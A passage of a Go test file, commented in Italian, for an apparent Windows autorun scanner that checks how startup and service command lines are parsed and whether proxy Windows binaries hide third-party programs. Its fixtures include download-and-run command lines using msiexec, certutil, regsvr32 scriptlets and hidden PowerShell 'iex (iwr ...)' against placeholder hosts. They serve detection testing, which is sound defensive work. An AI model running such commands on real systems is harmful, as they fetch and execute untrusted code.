		{`cmd.exe`, `/c start /min C:\"Program Files"\App\a.exe /q`, `C:\Program Files\App\a.exe`, true},
		{`cmd.exe`, `/c start "C:\Program Files\App\a.exe" /background`, ``, true},
		// cd attaccato a quello che segue.
		{`cmd.exe`, `/c cd\App & avvia.bat`, ``, true},
		{`cmd.exe`, `/c cd/d C:\App & a.bat`, ``, true},
		{`cmd.exe`, `/c cd.. & C:\x\a.bat`, `C:\x\a.bat`, true},
		{`cmd.exe`, `/c C:\Società\a.exe & C:\Città\b.exe`, `C:\Società\a.exe|C:\Città\b.exe`, true},
	} {
		targets, proxy := ProxyTargets(c.file, c.args)
		if got := strings.Join(targets, "|"); got != c.target || proxy != c.proxy {
			t.Errorf("ProxyTargets(%q, %q) = %q, %v; atteso %q, %v", c.file, c.args, got, proxy, c.target, c.proxy)
		}
	}
}

// Un comando che avvia più programmi: si elencano tutti quelli che non sono
// di Windows, ognuno con la sua firma, anche se il primo è di Microsoft.
func TestPiuProgrammiInUnComando(t *testing.T) {
	rd := testReader(newFakeEnv(`C:\Windows\System32\cmd.exe`, `C:\Windows\System32\whoami.exe`, `C:\Program Files\Acme\a.exe`, `C:\ProgramData\Bad.exe`))
	facts := func(it *item) {
		for _, a := range append([]*item{it}, puntatori(it.others)...) {
			a.entry.File = msFile("windows")
			switch a.target {
			case "":
			case `C:\Windows\System32\whoami.exe`:
				a.entry.Target = msFile("windows")
			default:
				a.entry.Target = &scan.FileFacts{Path: a.target}
			}
		}
	}
	const cmd = `cmd.exe /c C:\Windows\System32\whoami.exe & "C:\Program Files\Acme\a.exe" & C:\ProgramData\Bad.exe & powershell -enc AAAA`
	run := rd.commandItem(scan.AutorunEntry{Category: "logon", Kind: "run", Name: "x", Enabled: true}, cmd, false)
	svc := rd.serviceItem(rawService{Name: "Acme", Type: 0x10, Start: 2, Image: cmd, Account: "LocalSystem"})
	for _, it := range []item{run, svc} {
		facts(&it)
		entries, counts := assemble([]item{it})
		var got []string
		for _, e := range entries {
			if e.Name != it.entry.Name || !strings.Contains(e.Command, `Bad.exe`) {
				t.Errorf("voce diversa dalla prima: %+v", e)
			}
			if e.Target == nil {
				got = append(got, "")
			} else {
				got = append(got, e.Target.Path)
			}
		}
		if !reflect.DeepEqual(got, []string{`C:\Program Files\Acme\a.exe`, `C:\ProgramData\Bad.exe`, ""}) {
			t.Errorf("%s, programmi elencati: %q", it.entry.Category, got)
		}
		if c := counts[it.entry.Category]; c.Total != 3 || c.Microsoft != 0 {
			t.Errorf("%s, conteggi: %+v", it.entry.Category, c)
		}
	}
}

func puntatori(v []item) []*item {
	var out []*item
	for i := range v {
		out = append(out, &v[i])
	}
	return out
}

// Un programma di Windows che esegue ciò che riceve non rende «di Windows»
// la voce quando non si sa quale file esegua: si elenca (comando
// interpretato); quando lo si sa, conta quel file.
func TestProxyEntriesListed(t *testing.T) {
	rd := testReader(newFakeEnv(`C:\Windows\System32\msiexec.exe`, `C:\Windows\System32\certutil.exe`, `C:\Windows\System32\conhost.exe`, `C:\Windows\explorer.exe`))
	e := scan.AutorunEntry{Category: "logon", Kind: "run", Name: "x", Enabled: true}
	for _, c := range []struct {
		cmd    string
		target string
		listed bool
	}{
		{`C:\Windows\System32\msiexec.exe /q /i http://example.invalid/x.msi`, ``, true},
		{`C:\Windows\System32\certutil.exe -urlcache -f http://example.invalid/x C:\Users\Public\x.exe`, ``, true},
		{`C:\Windows\System32\conhost.exe --headless powershell.exe -w hidden -enc AAAA`, ``, true},
		{`C:\Windows\explorer.exe C:\Users\Public\x.exe`, `C:\Users\Public\x.exe`, true},
		{`C:\Windows\system32\rundll32.exe shell32.dll,ShellExec_RunDLL C:\Users\anna\AppData\Roaming\x.exe`, `C:\Users\anna\AppData\Roaming\x.exe`, true},
		{`regsvr32.exe /s /n /u /i:http://example.invalid/x.sct scrobj.dll`, ``, true},
		{`cmd.exe /c start /min powershell.exe -nop -w hidden -c "iex (iwr http://x)"`, ``, true},
		// Il servizio di Windows Installer resta di Windows.
		{`C:\Windows\System32\msiexec.exe /V`, ``, false},
	} {
		it := rd.commandItem(e, c.cmd, false)
		// I file come li verificherebbe Windows: tutti di Microsoft.
		it.entry.File = msFile("windows")
		if it.target != "" {
			it.entry.Target = &scan.FileFacts{Path: it.target, Folder: "appData", Signature: &scan.FileSignature{Status: "unsigned"}}
		}
		if it.target != c.target || windowsEntry(it) == c.listed {
			t.Errorf("%q: target %q, interpretato %v, nascosta %v", c.cmd, it.target, it.interpreted, windowsEntry(it))
		}
	}
}
